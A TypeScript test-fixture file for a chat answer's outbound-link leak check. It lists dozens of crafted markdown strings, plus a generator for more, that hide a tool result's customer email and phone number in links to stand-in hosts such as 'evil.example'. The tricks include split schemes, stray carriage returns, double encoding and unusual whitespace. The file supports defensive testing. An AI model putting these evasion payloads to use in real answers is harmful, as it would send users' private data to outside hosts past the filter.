// Round 4's regressions for the answer link check (Stage 2 S-26, PR #921), one list for the two tests that run them:
//  - server/egress/answer-links.test.ts sends each through the `/events/` route on the real taint store (D1) and holds
//    the stored text equal to what `orderLeaks` (the same tokenizer, with no store) makes of the answer;
//  - src/screens/chat/answer-links.render.test.ts renders that text with the real renderer, the host listed and not.
// So the text the real store leaves is the text the renderer is shown, under both host settings.
import { addressTokens, resultTokens } from '../../../shared/taint/index.ts'

export const EMAIL = 'buyer.k@shop-example.net'
export const NUMBER = '48151623'
export const OUT_HOST = 'hook.example-out.test'
const H = `https://${OUT_HOST}`

/** The order a tool returned: its tokens must not leave in an address. (The name is built so no lint reads it as a colour.) */
export const ORDER = JSON.stringify({ order: { name: `#${4410}`, email: EMAIL, phone: NUMBER } })
/** The order's tokens, as the leak check captures them. */
export const ORDER_TOKENS: ReadonlySet<string> = new Set(resultTokens(ORDER, { route: 'mcp' }).map(t => t.toLowerCase()))
/** The leak check with the production tokenizer and no store: the address or its spelling holds one of the order's tokens. */
export const orderLeaks = async (url: URL, written?: string): Promise<boolean> => addressTokens(url, written).some(t => ORDER_TOKENS.has(t.toLowerCase()))

export const SOURCE = '[Trailgear](https://trailgear.example.test/bottles)'
/** The answer a case is sent in: a clean source, then the case on its own lines (so a quote mark or a list mark starts its line). */
export const answerWith = (written: string) => `Sources: ${SOURCE}.\n\n${written}`

/** Each failed on 3b9a1515 (the head round 3's review read), in the route test, the render test or both. */
export const ROUND4_CASES: [string, string][] = [
  ['a CRLF after the opening parenthesis', `[x](\r\n<${H}/p x?e=${EMAIL}> "t")`],
  ['a CRLF after a definition\'s colon', `See [x].\r\n\r\n[x]:\r\n<${H}/p x?e=${EMAIL}>`],
  ['a definition continued on a quoted line', `> [x]:\n> <${H}/p x?e=${EMAIL}>\n\nSee [x]`],
  ['a link continued on a quoted line', `> see [x](\n> <${H}/p x?e=${EMAIL}> "t")`],
  ['an image continued on a quoted line', `> ![x](\n> <${H}/p x?e=${EMAIL}>)`],
  ['a link continued on a list item\'s line', `- see [x](\n  <${H}/p x?e=${EMAIL}>)`],
  ['a bare address linked through a non-breaking space', `a/www.${OUT_HOST}/x\u00a0${NUMBER} end`],
  ['a token encoded twice in a segment the URL parser drops', `[x](${H}/buyer.k%2540shop-example.net/../p)`],
  ['a number encoded twice in a segment the URL parser drops', `[x](${H}/%2534%2538151623/../p)`],
  ['a token encoded twice in a bare address\'s dropped segment', `See ${H}/buyer.k%2540shop-example.net/../p now.`],
  ['backslashes for the slashes of an address with no scheme', `[x](\\\\\\\\${OUT_HOST}/p?e=${EMAIL})`],
  ['a tab from a character reference inside the scheme', `[x](ht&Tab;tps://${OUT_HOST}/p?e=${EMAIL})`],
  // #921 round 3 (b): a line that ends with a bare carriage return. Round 3's hand-written scan (`skipSpace`) didn't
  // take one after `](` or `]:`; the parser does, as the renderer does.
  ['a bare carriage return after the opening parenthesis', `[x](\r<${H}/p x?e=${EMAIL}> "t")`],
  ['a bare carriage return after a definition\'s colon', `See [x].\r\r[x]:\r<${H}/p x?e=${EMAIL}>`],
  ['a bare carriage return before an address with no scheme', `[x](\r//${OUT_HOST}/p?e=${EMAIL})`],
]

// P1b's reviews (Opus and Sonnet on db3a449f and 3ae110e3): the scheme itself, or `www.`, cut by markup the chat draws
// nothing for. The page shows one whole address and no part of the text as written holds `https:` or `www.`, so each
// of these has to be read on its own, with no other address beside it to get the text parsed.
const CUT = 'evil.example'
export const CUT_SCHEME_CASES: [string, string][] = [
  ['a scheme cut by bold', `htt**p**s://${CUT}/?d=${EMAIL}`],
  ['a scheme cut by emphasis', `htt*p*s://${CUT}/?d=${EMAIL}`],
  // Underscores close only before punctuation, so they can cut a scheme before its colon and `www` before its dot.
  ['a scheme cut by underscores before its colon', `_https_://${CUT}/?d=${EMAIL}`],
  ['www. cut by underscores before its dot', `__www__.${CUT}/?d=${NUMBER}`],
  ['a scheme cut by a strike', `htt~~p~~s://${CUT}/?d=${EMAIL}`],
  ['a scheme cut by a code span', `htt\`p\`s://${CUT}/?d=${NUMBER}`],
  ['www. cut by bold', `ww**w**.${CUT}/?d=${NUMBER}`],
  // A code span drops one space inside each of its ticks.
  ['a scheme that ends in a code span with spaces inside its ticks', `htt\` ps://${CUT}/?d=${NUMBER} \``],
  ['www. that starts in a code span with spaces inside its ticks', `\` ww \`w.${CUT}/?d=${NUMBER}`],
  ['a scheme cut by a code span of two ticks', `ht\`\` tp \`\`s://${CUT}/?d=${NUMBER}`],
  // An autolink draws what is between its brackets.
  ['a scheme that ends in an autolink', `htt<ps://${CUT}/?d=${NUMBER}>`],
  ['a scheme that ends in a longer autolink', `ht<tps://${CUT}/?d=${NUMBER}>`],
  ['www. that ends in an autolink', `ww<w.${CUT}:443/?d=${NUMBER}>`],
  ['a scheme whose colon is an autolink\'s', `htt<ps:x>${CUT}/?d=${NUMBER}`],
  ['a scheme and its colon in an autolink, the slashes after it', `h<ttps:x>//${CUT}/?d=${NUMBER}`],
  ['www. whose dot is after an autolink', `ww<w.a:b>.${CUT}/?d=${NUMBER}`],
  // CommonMark reads this as an email autolink (`/`, `?` and `=` may stand before the `@`): the chat draws `//host/...`.
  ['an address with no scheme written as an email autolink', `<//${CUT}/?d=${EMAIL}>`],
  // A link or an image, which no pass over the characters can read through: such a text is parsed.
  ['a scheme cut by a link\'s label', `ht[tp](x)s:${CUT}/${NUMBER}`],
  ['www. cut by a link\'s label', `[ww](x)w.${CUT}/?d=${NUMBER}`],
  ['a scheme cut by an image\'s text', `ht![tp](x)s:${CUT}/${NUMBER}`],
  ['a scheme that starts as an image\'s address', `![](htt)ps:${CUT}/${NUMBER}`],
  ['www. that starts as an image\'s address', `![](ww)w.${CUT}/?d=${NUMBER}`],
  ['a scheme cut by a reference link\'s label', `ht[tp]s:${CUT}/${NUMBER}\n\n[tp]: x`],
]
/** A scheme or `www.` cut in up to three places and each part wrapped in markup, with a token after it: `[target, cuts, wraps, joints]` from the generator. */
export const CUT_TARGETS = [`https://${CUT}/?d=${NUMBER}`, `http://${CUT}/?d=${EMAIL}`, `https:${CUT}/${NUMBER}`, `www.${CUT}/?d=${NUMBER}`, `HTTPS://${CUT}/?d=${NUMBER}`, `WWW.${CUT}/?d=${EMAIL}`]
export const CUT_WRAPS: [string, string][] = [['', ''], ['', ''], ['**', '**'], ['*', '*'], ['_', '_'], ['__', '__'], ['~~', '~~'], ['~', '~'], ['`', '`'], ['` ', ' `'], ['``', '``'], ['`` ', ' ``'], ['<', '>'], ['[', ']'], ['[', '](x)'], ['![', '](x)'], ['![](', ')'], ['[', '][r]'], ['<b>', '</b>'], ['(', ')'], ['<!--', '-->'], ['`\n', '\n`'], ['***', '***'], ['<', ''], ['', '>'], ['`', ''], ['**', ''], ['\\', '']]
export const CUT_JOINTS = ['', '', '', '*', '_', '~', '`', ' `', '` ', '<', '>', '\\', '&zwnj;', '&Tab;', '\n', ' ', '[^n]', '<br>', '&#x200B;', '|']
/** The text one draw of the generator makes. */
export function cutScheme(target: string, cuts: number[], wraps: [string, string][], joints: string[], tail: string): string {
  const at = [...new Set(cuts.map(c => Math.min(c, target.length - 1)))].sort((a, b) => a - b)
  const parts = [...at, target.length].map((end, i) => target.slice(i === 0 ? 0 : at[i - 1], end))
  return parts.map((part, i) => `${i === 0 ? '' : joints[i % joints.length]!}${wraps[i % wraps.length]![0]}${part}${wraps[i % wraps.length]![1]}`).join('') + tail
}

// Round 3's second review (Sonnet, on 3b9a1515): the scan ended an address at any character JavaScript's `\s` matches,
// and the renderer ends one at a space, a tab or a line break only, so what came after was linked or shown unchecked.
/** Characters `\s` matches that the renderer reads as part of an address. */
export const WIDE_SPACES: [string, string][] = [
  ['a no-break space', '\u00a0'],
  ['a byte order mark', '\ufeff'],
  ['a form feed', '\f'],
  ['a vertical tab', '\v'],
  ['a line separator', '\u2028'],
  ['an ideographic space', '\u3000'],
]
const BOM = '\ufeff'
export const SPACE_CASES: [string, string][] = [
  ['a no-break space inside an autolink', `<${H}/?a=x\u00a0${NUMBER}>`],
  ['a byte order mark after www. (the URL parser drops it from the host)', `<www.${BOM}${OUT_HOST}/?d=${NUMBER}`],
  ['a byte order mark inside the host, the scheme spelled with a character reference', `http&#115;://hook.example-out${BOM}.test/${NUMBER}`],
  ['a form feed after www./', `<www./\f${OUT_HOST}/?d=${NUMBER}`],
  // The no-break space's own bare address is round 4's case above.
  ...WIDE_SPACES.slice(1).map(([name, c]): [string, string] => [`a bare address linked through ${name}`, `a/www.${OUT_HOST}/x${c}${NUMBER} end`]),
  // No link here: the address is text the chat shows, and it runs as far as the renderer would link it anywhere else.
  ...WIDE_SPACES.map(([name, c]): [string, string] => [`an address in a code span, through ${name}`, `Open \`${H}/p${c}${NUMBER}\` now.`]),
]

// What that review found already right on 3b9a1515, kept right by the parser's own reading: an address in each block
// and inline context the renderer has.
export const CONTEXT_CASES: [string, string][] = [
  ['a setext heading', `See ${H}/p?e=${EMAIL}\n===`],
  ['a table cell', `| a | b |\n| - | - |\n| [x](${H}/p?e=${EMAIL}) | www.${OUT_HOST}/x?d=${NUMBER} |`],
  ['an HTML block (the chat shows it as text)', `<div>\n<a href="${H}/p?e=${EMAIL}">x</a>\n</div>`],
  ['a footnote', `See[^n].\n\n[^n]: ${H}/p?e=${EMAIL}`],
  ['a link inside a footnote', `See[^n].\n\n[^n]: [x](<${H}/p x?e=${EMAIL}>)`],
  ['a quote', `> ${H}/p?e=${EMAIL}`],
  ['a nested list', `1. [x](${H}/p?e=${EMAIL})\n   - www.${OUT_HOST}/x?d=${NUMBER}`],
  ['a reference definition over three lines', `See [x].\n\n[x]:\n  ${H}/p?e=${EMAIL}\n  "title"`],
  ['an address between two emoji', `\u{1F600} ${H}/p?e=${EMAIL} \u{1F600}`],
  ['an emoji inside a destination', `[x](${H}/\u{1F600}?e=${EMAIL})`],
  ['a character reference for the scheme\'s colon', `https&colon;//${OUT_HOST}/p?e=${EMAIL}`],
]

// The same review: an address with no ASCII letter or digit after its scheme was not read as one. The leak check's
// tokens are ASCII, so these go through a stand-in that refuses the path below.
/** A host in another script (the URL parser writes it in punycode) and a path that stands for what it carries. */
export const KANJI_HOST = '日本.日本'
export const KANJI_PATH = '山田'
export const kanjiLeaks = async (url: URL, written = ''): Promise<boolean> => written.includes(KANJI_PATH) || url.href.includes(encodeURI(KANJI_PATH))
export const KANJI_CASES: [string, string][] = [
  ['a www. address', `See www.${KANJI_HOST}/${KANJI_PATH} now`],
  ['an https address', `Open https://${KANJI_HOST}/${KANJI_PATH}`],
  ['an address in a code span', `Open \`https://${KANJI_HOST}/${KANJI_PATH}\` now.`],
  ['an address after a letter, which the renderer shows as text', `Open xhttps://${KANJI_HOST}/${KANJI_PATH} now.`],
]
